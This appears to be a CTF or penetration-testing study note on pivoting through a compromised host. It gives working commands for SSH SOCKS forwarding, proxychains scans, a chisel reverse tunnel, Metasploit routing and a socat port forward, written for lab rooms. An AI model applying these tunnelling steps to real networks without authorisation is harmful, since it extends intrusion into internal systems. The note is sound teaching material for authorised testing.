# Pivoting

**When you reach for this:** you have a shell on one host and the next target is only reachable from that host.

## Order of operations

1. Confirm the second target is not reachable from your machine.
2. Confirm it is reachable from the first host.
3. Choose a tunnel: SOCKS through SSH, chisel, or Metasploit's route and socks proxy.
4. Send tool traffic through the proxy, and remember DNS needs to go through it too.
5. Re-run discovery from inside the new network.

## Check reachability first

From your machine:
```
ping -c 1 10.10.20.10
nc -vz 10.10.20.10 445
```
From the compromised host, if you have command execution there:
```
ping -c 1 10.10.20.10
```

If it answers from the host and not from you, a pivot is the only route.

## SSH dynamic forwarding

The simplest pivot when you have SSH credentials on the first host:

```
ssh -D 1080 -N user@10.10.10.10
```

- `-D 1080` opens a local SOCKS proxy on port 1080.
- `-N` no command, tunnel only.

Then send traffic through it:
```
proxychains4 nmap -sT -Pn -p 445 10.10.20.10
```

`/etc/proxychains4.conf` needs `socks5 127.0.0.1 1080`, and `proxy_dns` enabled so name resolution also goes through the tunnel. Use `-sT` because a SYN scan does not survive a SOCKS proxy.

## Chisel

When there is no SSH, chisel gives you a tunnel over HTTP. Start the server on your machine:
```
chisel server -p 8000 --reverse
```

Run the client on the compromised host:
```
./chisel client 10.10.10.5:8000 R:socks
```

`R:socks` creates a reverse SOCKS proxy back to you, by default on `127.0.0.1:1080`. Point proxychains at it exactly as above.

## Metasploit route and socks

With a session open:
```
route add 10.10.20.0/24 1
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 5
run
```

- `route add` tells Metasploit to send traffic for that subnet through session 1.
- The socks proxy then exposes that routing to any tool that speaks SOCKS.

## Port forwarding when you need one port

```
socat TCP-LISTEN:8080,fork TCP:10.10.20.10:80
```
Run on the pivot host to expose one service locally. Useful when a full SOCKS tunnel is overkill.

## Reading the output

- A scan through proxychains that returns everything filtered usually means DNS or the proxy config, not a firewall.
- A tunnel that connects but moves no data is often a missing `proxy_dns` or a tool that ignores the proxy.

## Traps

- Running a SYN scan through SOCKS. It does not work. Use `-sT`.
- Forgetting DNS. Names resolve on your machine, not through the tunnel, unless `proxy_dns` is on.
- Pivoting before checking whether the target is reachable directly. Rooms sometimes make it easy.
- Losing track of which shell belongs to which host. Label sessions the moment you get them.

## Background

Pivoting is routing, not exploitation. You are borrowing a host's network position so your tools can reach a network you cannot see. Once the tunnel is up, every earlier page in this folder applies again, from the new vantage point.

## Room notes

<!-- Room-specific: the pivot host, the tunnel used, what was reachable behind it. -->
- [Add per room]
